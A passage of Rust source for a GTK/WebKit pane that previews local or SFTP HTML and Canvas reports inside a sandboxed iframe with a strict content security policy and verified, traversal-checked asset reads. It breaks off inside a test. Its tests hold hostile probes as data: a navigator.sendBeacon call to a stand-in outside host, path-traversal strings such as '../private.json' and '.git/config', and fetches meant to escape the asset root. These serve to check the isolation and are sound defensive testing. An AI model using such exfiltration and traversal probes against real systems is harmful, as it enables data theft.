//! Native interactive preview of a verified local report or Canvas component.

mod editor;
mod engine;
mod export;
mod find;

use super::{authorized_root, canvas, reports};
use crate::knowledge_ui::source_browser::catalog::{FileCategory, SourceFile};
use crate::{
    knowledge_ui::remote_sources::{verify_route, within},
    remote_location::RemoteLocation,
    remote_ssh,
};
use gtk4::{self as gtk, gio, glib, prelude::*};
use jwm_file_core::{
    Cancellation, FileIdentity, FileKind, IndexChildKey, IndexChildState, observe_index_child,
    open_indexed_preview,
};
use jwm_knowledge::{
    local_source,
    store::{Root, SpaceId, Store},
};
use std::{
    cell::{Cell, RefCell},
    ffi::{CStr, OsStr},
    fmt::Write as _,
    io::Read,
    os::unix::ffi::OsStrExt,
    path::{Component, Path, PathBuf},
    rc::Rc,
    sync::{
        Arc,
        atomic::{AtomicUsize, Ordering},
    },
    time::Duration,
};

const REPORT_BYTES: usize = 16 * 1024 * 1024;
const ASSET_BYTES: usize = 8 * 1024 * 1024;
const ASSET_REQUESTS: usize = 48;
const ASSET_TOTAL: usize = 64 * 1024 * 1024;
const ASSET_BASE: &str = "jwm-report://assets/";
const REPORT_CSP: &str = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval' jwm-report:; style-src 'unsafe-inline' jwm-report:; img-src data: blob: jwm-report:; font-src data: jwm-report:; media-src data: blob: jwm-report:; connect-src jwm-report:; base-uri jwm-report:; form-action 'none'; object-src 'none'; worker-src 'none'; frame-src 'none'";

#[derive(Clone)]
pub(in crate::knowledge_ui) struct Source {
    target: Target,
    format: DocumentFormat,
}

#[derive(Clone, Copy, Eq, PartialEq)]
enum DocumentFormat {
    Html,
    Canvas,
    Markdown,
}

impl DocumentFormat {
    fn label(self) -> &'static str {
        match self {
            Self::Markdown => "编辑 Markdown",
            Self::Html | Self::Canvas => "交互预览",
        }
    }

    fn report_format(self) -> reports::Format {
        match self {
            Self::Html => reports::Format::Html,
            Self::Canvas => reports::Format::Code,
            Self::Markdown => reports::Format::Markdown,
        }
    }
}

#[derive(Clone)]
enum Target {
    Local {
        space: SpaceId,
        file: Box<SourceFile>,
    },
    Remote {
        root: RemoteLocation,
        file: RemoteLocation,
    },
}

impl Source {
    pub(super) fn from_file(space: SpaceId, file: &SourceFile) -> Option<Self> {
        let format = match file.category {
            FileCategory::Html => DocumentFormat::Html,
            FileCategory::Canvas => DocumentFormat::Canvas,
            FileCategory::Markdown => DocumentFormat::Markdown,
            _ => return None,
        };
        Some(Self {
            target: Target::Local {
                space,
                file: Box::new(file.clone()),
            },
            format,
        })
    }

    pub(in crate::knowledge_ui) fn from_remote(
        root: RemoteLocation,
        file: RemoteLocation,
    ) -> Option<Self> {
        if !within(&root, &file) {
            return None;
        }
        let RemoteLocation::Sftp { path, .. } = &file else {
            return None;
        };
        let extension = path.extension()?.to_str()?.to_ascii_lowercase();
        let format = match extension.as_str() {
            "htm" | "html" => DocumentFormat::Html,
            "tsx" | "jsx" => DocumentFormat::Canvas,
            _ => return None,
        };
        Some(Self {
            target: Target::Remote { root, file },
            format,
        })
    }
}

#[derive(Clone)]
enum Scope {
    Local { space: SpaceId, root: Root },
    Remote(RemoteLocation),
}

struct Prepared {
    html: Option<String>,
    assets: Scope,
    original: String,
    relative: PathBuf,
    version: Option<jwm_content_core::FileVersion>,
}

pub(super) struct Resources {
    scope: Arc<Scope>,
    requests: Cell<usize>,
    read_bytes: Arc<AtomicUsize>,
    cancel: PreviewCancel,
}

pub(super) struct Asset {
    scope: Arc<Scope>,
    path: PathBuf,
    content_type: &'static CStr,
    read_bytes: Arc<AtomicUsize>,
    cancel: PreviewCancel,
}

#[derive(Clone, Default)]
struct PreviewCancel {
    local: Cancellation,
    remote: gio::Cancellable,
}

impl PreviewCancel {
    fn cancel(&self) {
        self.local.cancel();
        self.remote.cancel();
    }
}

impl Resources {
    fn new(scope: Scope) -> Rc<Self> {
        Rc::new(Self {
            scope: Arc::new(scope),
            requests: Cell::new(0),
            read_bytes: Arc::new(AtomicUsize::new(0)),
            cancel: PreviewCancel::default(),
        })
    }

    fn cancel(&self) {
        self.cancel.cancel();
    }

    fn obtain(&self, uri: &str) -> Option<Asset> {
        if self.requests.get() >= ASSET_REQUESTS
            || self.read_bytes.load(Ordering::Relaxed) >= ASSET_TOTAL
            || self.cancel.local.check().is_err()
        {
            return None;
        }
        let path = asset_path(uri)?;
        let content_type = content_type(&path)?;
        self.requests.set(self.requests.get() + 1);
        Some(Asset {
            scope: self.scope.clone(),
            path,
            content_type,
            read_bytes: self.read_bytes.clone(),
            cancel: self.cancel.clone(),
        })
    }
}

fn asset_path(uri: &str) -> Option<PathBuf> {
    let path = uri.strip_prefix(ASSET_BASE)?.split(['?', '#']).next()?;
    if path.is_empty() || path.len() > 4096 {
        return None;
    }
    let mut result = PathBuf::new();
    for component in path.split('/') {
        let bytes = glib::Uri::unescape_bytes(component, Some("/\\")).ok()?;
        if bytes.is_empty() || bytes[0] == b'.' || bytes.contains(&0) {
            return None;
        }
        result.push(OsStr::from_bytes(&bytes));
    }
    result
        .components()
        .all(|component| matches!(component, Component::Normal(_)))
        .then_some(result)
}

fn content_type(path: &Path) -> Option<&'static CStr> {
    match path.extension()?.to_str()?.to_ascii_lowercase().as_str() {
        "js" | "mjs" => Some(c"text/javascript"),
        "css" => Some(c"text/css"),
        "csv" => Some(c"text/csv"),
        "tsv" => Some(c"text/tab-separated-values"),
        "json" => Some(c"application/json"),
        "png" => Some(c"image/png"),
        "jpg" | "jpeg" => Some(c"image/jpeg"),
        "webp" => Some(c"image/webp"),
        "gif" => Some(c"image/gif"),
        "svg" => Some(c"image/svg+xml"),
        "woff2" => Some(c"font/woff2"),
        "woff" => Some(c"font/woff"),
        "mp4" => Some(c"video/mp4"),
        "webm" => Some(c"video/webm"),
        "wav" => Some(c"audio/wav"),
        "mp3" => Some(c"audio/mpeg"),
        _ => None,
    }
}

impl Asset {
    async fn read(self) -> Option<(Vec<u8>, &'static CStr)> {
        let content_type = self.content_type;
        let data = match self.scope.as_ref() {
            Scope::Local { root, .. } => {
                let local_path = root.path.join(&self.path);
                let _hold = crate::device_release::hold_transfer(&[&local_path]).ok()?;
                gio::spawn_blocking(move || self.read_local())
                    .await
                    .ok()??
            }
            Scope::Remote(root) => self.read_remote(root).await?,
        };
        Some((data, content_type))
    }

    fn read_local(&self) -> Option<Vec<u8>> {
        let Scope::Local { space, root } = self.scope.as_ref() else {
            return None;
        };
        let cancel = &self.cancel.local;
        cancel.check().ok()?;
        let store = Store::from_environment().ok()?;
        let authorized = || {
            store
                .roots(*space)
                .ok()
                .is_some_and(|roots| roots.contains(root))
                && local_source::root_identity(&root.path)
                    .ok()
                    .is_some_and(|identity| identity.key_bytes().as_slice() == root.identity)
        };
        if !authorized() {
            return None;
        }
        let relative = &self.path;
        let parent = relative.parent()?;
        let absolute_parent = if parent.as_os_str().is_empty() {
            root.path.clone()
        } else {
            root.path.join(parent)
        };
        let directory = local_source::root_identity(&absolute_parent).ok()?;
        let key = IndexChildKey {
            directory: parent.to_path_buf(),
            directory_identity: FileIdentity {
                device: directory.device,
                inode: directory.inode,
            },
            name: relative.file_name()?.to_owned(),
        };
        let witness = local_source::root_identity(&root.path).ok()?;
        if witness.key_bytes().as_slice() != root.identity {
            return None;
        }
        let root_identity = FileIdentity {
            device: witness.device,
            inode: witness.inode,
        };
        let IndexChildState::Present {
            kind: FileKind::Regular,
            identity,
        } = observe_index_child(&root.path, root_identity, &key, cancel).ok()?
        else {
            return None;
        };
        let asset = open_indexed_preview(
            &root.path,
            root_identity,
            relative,
            key.directory_identity,
            identity,
            cancel,
        )
        .ok()?;
        let size = usize::try_from(asset.version().byte_len()).ok()?;
        if size > ASSET_BYTES {
            return None;
        }
        // Reserve total bytes before allocation, including concurrent requests.
        reserve_asset_bytes(&self.read_bytes, size, ASSET_TOTAL)?;
        let mut data = Vec::new();
        asset
            .clone_input()
            .ok()?
            .take(size as u64 + 1)
            .read_to_end(&mut data)
            .ok()?;
        if data.len() != size || !authorized() {
            return None;
        }
        asset.verify(cancel).ok()?;
        let IndexChildState::Present {
            kind: FileKind::Regular,
            identity: current,
        } = observe_index_child(&root.path, root_identity, &key, cancel).ok()?
        else {
            return None;
        };
        (current == identity).then_some(data)
    }

    async fn read_remote(&self, root: &RemoteLocation) -> Option<Vec<u8>> {
        let mut location = root.clone();
        for part in self.path.components() {
            let Component::Normal(name) = part else {
                return None;
            };
            location = location.child(name)?;
        }
        if !within(root, &location) {
            return None;
        }
        reserve_asset_bytes(&self.read_bytes, ASSET_BYTES, ASSET_TOTAL)?;
        let result = read_remote(&location, ASSET_BYTES, &self.cancel.remote)
            .await
            .ok();
        self.read_bytes.fetch_sub(
            ASSET_BYTES - result.as_ref().map_or(0, Vec::len),
            Ordering::Relaxed,
        );
        result
    }
}

/// Reserve from the same atomic byte ceiling on local and remote previews.
fn reserve_asset_bytes(counter: &AtomicUsize, bytes: usize, limit: usize) -> Option<()> {
    let mut used = counter.load(Ordering::Relaxed);
    loop {
        let next = used.checked_add(bytes).filter(|&sum| sum <= limit)?;
        match counter.compare_exchange_weak(used, next, Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => return Some(()),
            Err(current) => used = current,
        }
    }
}

#[test]
fn concurrent_web_asset_reservations_do_not_exceed_the_byte_ceiling() {
    let counter = AtomicUsize::new(0);
    let start = std::sync::Barrier::new(8);
    std::thread::scope(|scope| {
        let jobs = (0..8)
            .map(|_| {
                scope.spawn(|| {
                    start.wait();
                    (0..32)
                        .filter(|_| reserve_asset_bytes(&counter, 3, 77).is_some())
                        .count()
                })
            })
            .collect::<Vec<_>>();
        let reserved = jobs
            .into_iter()
            .map(|job| job.join().unwrap())
            .sum::<usize>();
        assert_eq!(reserved, 25);
    });
    assert_eq!(counter.load(Ordering::Relaxed), 75);
    assert_eq!(reserve_asset_bytes(&counter, 3, 77), None);
    assert_eq!(reserve_asset_bytes(&counter, usize::MAX, usize::MAX), None);
    counter.fetch_sub(3, Ordering::Relaxed);
    assert_eq!(reserve_asset_bytes(&counter, 5, 77), Some(()));
    assert_eq!(counter.load(Ordering::Relaxed), 77);
}

fn asset_base(path: &Path) -> String {
    let mut base = ASSET_BASE.to_owned();
    for &byte in path.as_os_str().as_bytes() {
        if byte.is_ascii_alphanumeric() || b"/-._~".contains(&byte) {
            base.push(char::from(byte));
        } else {
            let _ = write!(base, "%{byte:02X}");
        }
    }
    if !base.ends_with('/') {
        base.push('/');
    }
    base
}

fn report_document(source: &str, base: &str) -> String {
    let inner = format!(
        "<!doctype html><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"{REPORT_CSP}\"><base href=\"{base}\">{source}"
    );
    let escaped = glib::markup_escape_text(&inner);
    format!(
        "<!doctype html><meta charset=\"utf-8\"><style>html,body,iframe{{margin:0;width:100%;height:100%;border:0;display:block}}</style><iframe title=\"交互式报告\" sandbox=\"allow-scripts\" srcdoc=\"{escaped}\"></iframe>"
    )
}

fn limit(format: DocumentFormat) -> usize {
    match format {
        DocumentFormat::Html => REPORT_BYTES,
        DocumentFormat::Canvas => canvas::MAX_SOURCE_BYTES,
        DocumentFormat::Markdown => 8 * 1024 * 1024,
    }
}

fn build(
    source: &str,
    file: &Path,
    format: DocumentFormat,
    assets: Scope,
) -> Result<Prepared, String> {
    let base = asset_base(file.parent().unwrap_or_else(|| Path::new("")));
    let html = match format {
        DocumentFormat::Html => Some(report_document(source, &base)),
        DocumentFormat::Canvas => {
            let path =
                jwm_file_core::display_native_name(file.file_name().unwrap_or(file.as_os_str()));
            Some(canvas::document_with_assets(source, &path, &base)?)
        }
        DocumentFormat::Markdown => None,
    };
    let html = html.map(comparison_document);
    Ok(Prepared {
        html,
        assets,
        original: source.to_owned(),
        relative: file.to_path_buf(),
        version: None,
    })
}

fn prepare_local(
    space: SpaceId,
    file: &SourceFile,
    format: DocumentFormat,
    cancel: &Cancellation,
) -> Result<Prepared, String> {
    let store = Store::from_environment().map_err(|error| error.to_string())?;
    let root = authorized_root(&store, space, file, cancel)?;
    let witness = local_source::root_identity(&root.path).map_err(|error| error.to_string())?;
    if witness.key_bytes().as_slice() != root.identity {
        return Err("报告来源已更改。".into());
    }
    let text = local_source::read_selected_text(
        &root.path,
        witness,
        &file.relative,
        file.identity,
        limit(format),
        cancel,
    )
    .map_err(|error| error.to_string())?;
    if authorized_root(&store, space, file, cancel)? != root {
        return Err("报告来源已更改。".into());
    }
    let mut prepared = build(
        &text.text,
        &file.relative,
        format,
        Scope::Local { space, root },
    )?;
    prepared.version = Some(text.version);
    Ok(prepared)
}

async fn read_remote(
    file: &RemoteLocation,
    limit: usize,
    cancel: &gio::Cancellable,
) -> Result<Vec<u8>, String> {
    let parent = file.parent().ok_or("报告地址无效。")?;
    let result = glib::future_with_timeout(Duration::from_secs(40), async {
        verify_route(&parent, cancel).await?;
        let bytes = remote_ssh::read_document(&file.uri(), limit, cancel).await?;
        verify_route(&parent, cancel).await?;
        Ok(bytes)
    })
    .await;
    result.map_err(|_| "读取远程报告或资源超时。".to_owned())?
}

async fn prepare(source: Source, cancel: PreviewCancel) -> Result<Prepared, String> {
    let format = source.format;
    match source.target {
        Target::Local { space, file } => {
            let _hold = crate::device_release::hold_transfer(&[&file.full])?;
            gio::spawn_blocking(move || prepare_local(space, &file, format, &cancel.local))
                .await
                .map_err(|_| "无法读取交互预览。".to_owned())?
        }
        Target::Remote { root, file } => {
            let bytes = read_remote(&file, limit(format), &cancel.remote).await?;
            let (
                RemoteLocation::Sftp { path, .. },
                RemoteLocation::Sftp {
                    path: root_path, ..
                },
            ) = (&file, &root)
            else {
                return Err("远程报告来源无效。".into());
            };
            let relative = path
                .strip_prefix(root_path)
                .map_err(|_| "远程报告不在所选来源内。")?
                .to_path_buf();
            let text = String::from_utf8(bytes).map_err(|_| "交互报告需要 UTF-8 编码。")?;
            gio::spawn_blocking(move || build(&text, &relative, format, Scope::Remote(root)))
                .await
                .map_err(|_| "无法读取交互预览。".to_owned())?
        }
    }
}

type SourceSaved = Box<dyn Fn(SpaceId, PathBuf, FileIdentity)>;
type DocumentSaved = Box<dyn Fn(&str, reports::Format)>;

pub(in crate::knowledge_ui) struct Pane {
    button: gtk::ToggleButton,
    page: gtk::Box,
    status: gtk::Label,
    stage: gtk::Box,
    markdown: reports::Pane,
    export: gtk::Button,
    html_controls: gtk::Box,
    viewport: gtk::ComboBoxText,
    reload: gtk::Button,
    find: Rc<find::Bar>,
    editor: Rc<editor::Pane>,
    prepared: RefCell<Option<Prepared>>,
    saved: RefCell<Vec<SourceSaved>>,
    document_saved: RefCell<Option<DocumentSaved>>,
    source: RefCell<Option<Source>>,
    presentation: RefCell<Option<(engine::Engine, Rc<Resources>)>>,
    epoch: Cell<u64>,
    cancel: RefCell<Option<PreviewCancel>>,
}

impl Pane {
    pub(in crate::knowledge_ui) fn new(stack: &gtk::Stack) -> Rc<Self> {
        let button = gtk::ToggleButton::with_label("交互预览");
        button.set_widget_name("jwm-knowledge-interactive-toggle");
        button.set_tooltip_text(Some("打开隔离的交互预览或 Markdown 分屏编辑"));
        button.set_halign(gtk::Align::Start);
        button.set_visible(false);
        let page = gtk::Box::new(gtk::Orientation::Vertical, 0);
        page.set_vexpand(true);
        let status = gtk::Label::builder()
            .wrap(true)
            .selectable(true)
            .xalign(0.0)
            .build();
        status.set_widget_name("jwm-knowledge-interactive-status");
        page.append(&status);
        let editor = editor::Pane::new();
        let toolbar = gtk::Box::new(gtk::Orientation::Horizontal, 6);
        toolbar.append(editor.toggle());
        let export = gtk::Button::with_label("导出 HTML…");
        export.set_widget_name("jwm-knowledge-interactive-export");
        toolbar.append(&export);
        let find = find::Bar::new();
        toolbar.append(find.button());
        page.append(&toolbar);
        page.append(find.widget());
        let html_controls = gtk::Box::new(gtk::Orientation::Horizontal, 6);
        html_controls.set_widget_name("jwm-knowledge-html-controls");
        html_controls.set_visible(false);
        html_controls.append(&gtk::Label::new(Some("报告视口：")));
        let viewport = gtk::ComboBoxText::new();
        viewport.set_widget_name("jwm-knowledge-html-viewport");
        crate::browser_chrome::accessible_text(&viewport, "HTML 报告视口宽度", None);
        for (value, label) in [
            ("100%", "100% 铺满"),
            ("1440", "1440px 宽屏"),
            ("1024", "1024px 标准"),
            ("768", "768px 平板"),
        ] {
            viewport.append(Some(value), label);
        }
        viewport.set_active_id(Some("100%"));
        html_controls.append(&viewport);
        let reload = gtk::Button::with_label("重新加载报告");
        reload.set_widget_name("jwm-knowledge-html-reload");
        reload.set_tooltip_text(Some("重新验证并加载报告，保留未保存的编辑草稿"));
        html_controls.append(&reload);
        page.append(&html_controls);
        let stage = gtk::Box::new(gtk::Orientation::Vertical, 0);
        stage.set_vexpand(true);
        let markdown_text = gtk::TextView::builder()
            .editable(false)
            .wrap_mode(gtk::WrapMode::WordChar)
            .build();
        markdown_text.set_widget_name("jwm-knowledge-live-markdown-preview");
        let markdown = reports::Pane::new(&markdown_text);
        markdown.widget().set_visible(false);
        stage.append(markdown.widget());
        let split = gtk::Paned::builder()
            .orientation(gtk::Orientation::Horizontal)
            .start_child(&stage)
            .end_child(editor.widget())
            .position(520)
            .vexpand(true)
            .build();
        page.append(&split);
        let pane = Rc::new(Self {
            button,
            page,
            status,
            stage,
            markdown,
            export: export.clone(),
            html_controls,
            viewport,
            reload,
            find,
            editor,
            prepared: RefCell::default(),
            saved: RefCell::default(),
            document_saved: RefCell::default(),
            source: RefCell::default(),
            presentation: RefCell::default(),
            epoch: Cell::default(),
            cancel: RefCell::default(),
        });
        let weak = Rc::downgrade(&pane);
        pane.viewport.connect_changed(move |_| {
            if let Some(pane) = weak.upgrade() {
                pane.apply_viewport();
            }
        });
        let weak = Rc::downgrade(&pane);
        pane.reload.connect_clicked(move |_| {
            if let Some(pane) = weak.upgrade() {
                let source = pane.source.borrow().clone();
                if let Some(source) = source.filter(|s| s.format == DocumentFormat::Html) {
                    pane.run(source);
                }
            }
        });
        let weak = Rc::downgrade(&pane);
        export.connect_clicked(move |_| {
            let Some(pane) = weak.upgrade() else { return };
            let Some(source) = pane
                .editor
                .source()
                .or_else(|| pane.source.borrow().clone())
            else {
                return;
            };
            let Some(parent) = pane.page.root().and_downcast::<gtk::Window>() else {
                return;
            };
            match pane.editor.text() {
                Some(text) => export::present_text(source, text, &parent),
                None => export::present(source, &parent),
            }
        });
        let weak = Rc::downgrade(&pane);
        pane.editor.connect_saved(move |source| {
            if let Some(pane) = weak.upgrade() {
                if let Target::Local { space, file } = &source.target {
                    for callback in pane.saved.borrow().iter() {
                        callback(*space, file.full.clone(), file.identity);
                    }
                }
                if pane.source.borrow().as_ref().is_some_and(|current| {
                    editor::source_key(current) == editor::source_key(&source)
                }) {
                    if let Some(text) = pane.editor.text()
                        && let Some(saved) = pane.document_saved.borrow().as_ref()
                    {
                        saved(&text, source.format.report_format());
                    }
                    pane.source.replace(Some(source));
                }
            }
        });
        let weak = Rc::downgrade(&pane);
        pane.editor.connect_changed(move |text| {
            if let Some(pane) = weak.upgrade() {
                pane.render_draft(text);
            }
        });
        let weak_pane = Rc::downgrade(&pane);
        let weak_stack = stack.downgrade();
        pane.button.connect_toggled(move |button| {
            let (Some(pane), Some(stack)) = (weak_pane.upgrade(), weak_stack.upgrade()) else {
                return;
            };
            if button.is_active() {
                let Some(source) = pane.source.borrow().clone() else {
                    return;
                };
                button.set_label("返回正文与源码");
                stack.set_visible_child_name("interactive");
                pane.run(source);
            } else {
                pane.stop();
                if let Some(source) = pane.source.borrow().as_ref() {
                    button.set_label(source.format.label());
                }
                if stack.visible_child_name().as_deref() == Some("interactive") {
                    stack.set_visible_child_name("text");
                }
            }
        });
        find::bind_shortcuts(&pane);
        pane
    }

    pub(in crate::knowledge_ui) fn connect_source_saved(
        &self,
        saved: impl Fn(SpaceId, PathBuf, FileIdentity) + 'static,
    ) {
        self.saved.borrow_mut().push(Box::new(saved));
    }

    pub(super) fn connect_document_saved(&self, saved: impl Fn(&str, reports::Format) + 'static) {
        self.document_saved.replace(Some(Box::new(saved)));
    }

    pub(in crate::knowledge_ui) fn widget(&self) -> &gtk::Box {
        &self.page
    }
    pub(in crate::knowledge_ui) fn button(&self) -> &gtk::ToggleButton {
        &self.button
    }

    pub(in crate::knowledge_ui) fn set_source(&self, source: Option<Source>) {
        self.stop();
        self.find.scope(
            source
                .as_ref()
                .is_some_and(|source| source.format == DocumentFormat::Html),
        );
        self.editor.clear();
        self.prepared.take();
        self.button.set_active(false);
        self.button.set_visible(source.is_some());
        self.html_controls.set_visible(
            source
                .as_ref()
                .is_some_and(|s| s.format == DocumentFormat::Html),
        );
        self.export.set_visible(
            source
                .as_ref()
                .is_some_and(|source| source.format != DocumentFormat::Markdown),
        );
        if let Some(source) = source.as_ref() {
            self.button.set_label(source.format.label());
        }
        let source = source.map(|source| self.editor.known_source(&source).unwrap_or(source));
        self.source.replace(source);
    }

    pub(super) fn begin_live_edit(self: &Rc<Self>) {
        if self.source.borrow().is_some() {
            self.button.set_active(true);
            self.editor.toggle().set_active(true);
        }
    }

    fn stop(&self) {
        self.find.reset();
        self.reload.set_sensitive(true);
        if let Some(cancel) = self.cancel.take() {
            cancel.cancel();
        }
        self.epoch.set(self.epoch.get().wrapping_add(1));
        self.markdown.clear();
        self.markdown.widget().set_visible(false);
        if let Some((engine, resources)) = self.presentation.take() {
            resources.cancel();
            self.stage.remove(engine.widget());
        }
    }

    fn render_draft(&self, text: String) {
        if self
            .source
            .borrow()
            .as_ref()
            .is_some_and(|source| source.format == DocumentFormat::Markdown)
        {
            let visible = &text
                [..text.floor_char_boundary(jwm_file_core::TEXT_PREVIEW_LIMIT.min(text.len()))];
            self.status.set_text("正在显示 Markdown 预览前 128 KiB。");
            self.status.set_visible(visible.len() != text.len());
            self.markdown
                .show(visible, &text, reports::Format::Markdown);
            self.markdown.widget().set_visible(true);
            return;
        }
        let result = {
            let prepared = self.prepared.borrow();
            let source = self.source.borrow();
            prepared
                .as_ref()
                .zip(source.as_ref())
                .map(|(work, source)| {
                    build(&text, &work.relative, source.format, work.assets.clone())
                })
        };
        let Some(result) = result else { return };
        let work = match result {
            Ok(work) => work,
            Err(error) => {
                self.status.set_visible(true);
                self.status.set_text(&error);
                return;
            }
        };
        self.find.reset();
        if let Some((engine, resources)) = self.presentation.take() {
            resources.cancel();
            self.stage.remove(engine.widget());
        }
        let resources = Resources::new(work.assets);
        let Some(html) = work.html else { return };
        let html = if self
            .source
            .borrow()
            .as_ref()
            .is_some_and(|s| s.format == DocumentFormat::Html)
        {
            viewport_document(html, self.viewport.active_id().as_deref())
        } else {
            html
        };
        match engine::Engine::new(&html, resources.clone()) {
            Ok(engine) => {
                self.status.set_visible(false);
                self.stage.append(engine.widget());
                if self
                    .source
                    .borrow()
                    .as_ref()
                    .is_some_and(|source| source.format == DocumentFormat::Html)
                {
                    self.find.bind(&engine);
                }
                self.presentation.replace(Some((engine, resources)));
            }
            Err(error) => {
                self.status.set_visible(true);
                self.status.set_text(&error);
            }
        }
    }

    fn run(self: &Rc<Self>, source: Source) {
        self.stop();
        self.status.set_visible(true);
        self.status.set_text("正在读取并验证交互报告…");
        self.reload.set_sensitive(false);
        let cancel = PreviewCancel::default();
        self.cancel.replace(Some(cancel.clone()));
        let epoch = self.epoch.get();
        let weak = Rc::downgrade(self);
        glib::spawn_future_local(async move {
            let original_source = source.clone();
            let result = prepare(source.clone(), cancel).await;
            let result = match result {
                Err(error)
                    if weak
                        .upgrade()
                        .is_some_and(|pane| pane.editor.has_draft(&source)) =>
                {
                    // Retained text can still be previewed after the original
                    // changes. Its save keeps the old baseline and reports a
                    // conflict until the user explicitly reloads or exports.
                    let pane = weak.upgrade().expect("retained editor");
                    if pane.epoch.get() != epoch {
                        return;
                    }
                    pane.editor.activate_existing(&source);
                    let draft = pane.editor.text().unwrap_or_default();
                    let recovery = match &source.target {
                        Target::Local { space, file } => {
                            let store = Store::from_environment();
                            store
                                .ok()
                                .and_then(|store| store.roots(*space).ok())
                                .and_then(|roots| {
                                    roots.into_iter().find(|root| root.path == file.root)
                                })
                                .ok_or(error.clone())
                                .and_then(|root| {
                                    build(
                                        &draft,
                                        &file.relative,
                                        source.format,
                                        Scope::Local {
                                            space: *space,
                                            root,
                                        },
                                    )
                                })
                        }
                        Target::Remote { root, file } => {
                            let (
                                RemoteLocation::Sftp { path, .. },
                                RemoteLocation::Sftp {
                                    path: root_path, ..
                                },
                            ) = (file, root)
                            else {
                                return;
                            };
                            path.strip_prefix(root_path)
                                .map_err(|_| error.clone())
                                .and_then(|relative| {
                                    build(
                                        &draft,
                                        relative,
                                        source.format,
                                        Scope::Remote(root.clone()),
                                    )
                                })
                        }
                    };
                    pane.editor.status_message(&format!(
                        "原文件已更改或无法读取，正在预览保留的草稿。{error}"
                    ));
                    recovery
                }
                result => result,
            };
            let Some(pane) = weak.upgrade().filter(|pane| pane.epoch.get() == epoch) else {
                return;
            };
            pane.cancel.take();
            pane.reload.set_sensitive(true);
            match result {
                Ok(work) => {
                    let markdown = original_source.format == DocumentFormat::Markdown;
                    pane.editor
                        .set_document(original_source, work.original.clone(), work.version);
                    if markdown {
                        pane.editor.toggle().set_active(true);
                    }
                    let draft = pane.editor.text().unwrap_or_else(|| work.original.clone());
                    pane.prepared.replace(Some(work));
                    pane.render_draft(draft);
                }
                Err(error) => pane.status.set_text(&error),
            }
        });
    }
}

impl Drop for Pane {
    fn drop(&mut self) {
        self.stop();
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::{fs, net::TcpListener, time::Duration};

    #[test]
    fn report_assets_are_relative_and_typed() {
        let path = asset_path("jwm-report://assets/img/curve%20one.png?v=1").unwrap();
        assert_eq!(path, Path::new("img/curve one.png"));
        assert_eq!(content_type(&path), Some(c"image/png"));
        for path in [
            "../private.json",
            "%2e%2e/private.json",
            ".git/config",
            "sub%2Fother.js",
            "sub/%00.js",
            "sub%5Cother.js",
        ] {
            assert!(
                asset_path(&format!("{ASSET_BASE}{path}")).is_none(),
                "{path}"
            );
        }
        assert!(asset_path("https://external.invalid/assets/visual.js").is_none());
        assert!(content_type(Path::new("private.key")).is_none());
        assert!(content_type(Path::new("untrusted.html")).is_none());
    }

    #[test]
    fn wrapper_has_only_an_opaque_script_frame() {
        let page = report_document(
            r#"<script>navigator.sendBeacon('https://outside.invalid','a')</script><button id="go">Run</button>"#,
            &asset_base(Path::new("测/plots")),
        );
        assert!(page.contains("sandbox=\"allow-scripts\""));
        assert!(page.contains("connect-src jwm-report:"));
        assert!(page.contains("jwm-report://assets/%E6%B5%8B/plots/"));
        assert!(page.contains("&lt;script&gt;"));
        assert!(!page.contains("<script>"));
        assert!(!page.contains("allow-same-origin"));
    }

    #[test]
    #[ignore = "requires an isolated GTK display, XDG profile, and WebKitGTK 6"]
    fn native_webkit_report_runs_interactions_and_only_reads_verified_assets() {
        gtk::init().unwrap();
        let data = PathBuf::from(std::env::var_os("XDG_DATA_HOME").expect("isolated XDG data"));
        assert!(data.starts_with(std::env::temp_dir()));
        let root_path = data.join("report-fixture");
        fs::create_dir_all(root_path.join("project/img")).unwrap();
        fs::write(root_path.join("project/data.json"), "{\"value\":42}").unwrap();
        fs::write(root_path.join("outside.json"), "{\"value\":99}").unwrap();
        fs::write(data.join("escape.json"), "{\"value\":77}").unwrap();
        std::os::unix::fs::symlink("../outside.json", root_path.join("project/link.json")).unwrap();
        let external = TcpListener::bind("127.0.0.1:0").unwrap();
        external.set_nonblocking(true).unwrap();
        let script = r#"
          <button id="update">Read</button><output id="value">empty</output>
          <script>
            async function read(path) {
              try { const response = await fetch(path); return response.ok ? (await response.json()).value : 'denied'; }
              catch (_) { return 'denied'; }
            }
            document.querySelector('button').onclick = async () => {
              let host = 'accessible';
              try { parent.document.body.dataset.shared = 'yes'; } catch (_) { host = 'opaque'; }
              const data = await read('data.json');
              const link = await read('link.json');
              const above = await read('../outside.json');
              const escape = await read('../../escape.json');
              const external = await read('EXTERNAL');
              document.querySelector('output').textContent = data;
              parent.postMessage([data, link, above, escape, external, host].join('|'), '*');
            };
            window.addEventListener('message', event => {
              if (event.source === parent && event.data === 'click') document.querySelector('button').click();
            });
          </script>"#
            .replace("EXTERNAL", &format!("http://{}/probe", external.local_addr().unwrap()));
        let mut store = Store::from_environment().unwrap();
        let space = store.create_space("Report test").unwrap();
        let identity = local_source::root_identity(&root_path).unwrap();
        store
            .allow_root(space, &root_path, &identity.key_bytes())
            .unwrap();
        let resources = Resources::new(Scope::Local {
            space,
            root: store.roots(space).unwrap().remove(0),
        });
        let engine = engine::Engine::new(
            &report_document(&script, &asset_base(Path::new("project"))),
            resources,
        )
        .unwrap();
        let window = gtk::Window::builder()
            .default_width(640)
            .default_height(480)
            .child(engine.widget())
            .build();
        window.present();
        glib::MainContext::default().block_on(async {
            glib::future_with_timeout(Duration::from_secs(20), async {
                while engine.evaluate("!!document.querySelector('iframe') && document.readyState === 'complete'").await.unwrap() != "true" {
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
                engine.evaluate("window.addEventListener('message', e => window.testResult = e.data); document.querySelector('iframe').contentWindow.postMessage('click', '*'); 0").await.unwrap();
                loop {
                    let result = engine.evaluate("window.testResult || ''").await.unwrap();
                    if !result.is_empty() {
                        assert_eq!(result, "42|denied|99|denied|denied|opaque");
                        break;
                    }
                    glib::timeout_future(Duration::from_millis(25)).await;
                }
            }).await.expect("interactive WebKit report did not complete");
        });
        assert!(
            matches!(external.accept(), Err(error) if error.kind() == std::io::ErrorKind::WouldBlock)
        );
        window.close();
    }

    #[test]
    #[ignore = "requires isolated GTK and WebKitGTK 6"]
    fn native_webkit_canvas_updates_button_state_in_opaque_frame() {
        gtk::init().unwrap();
        let source = r#"
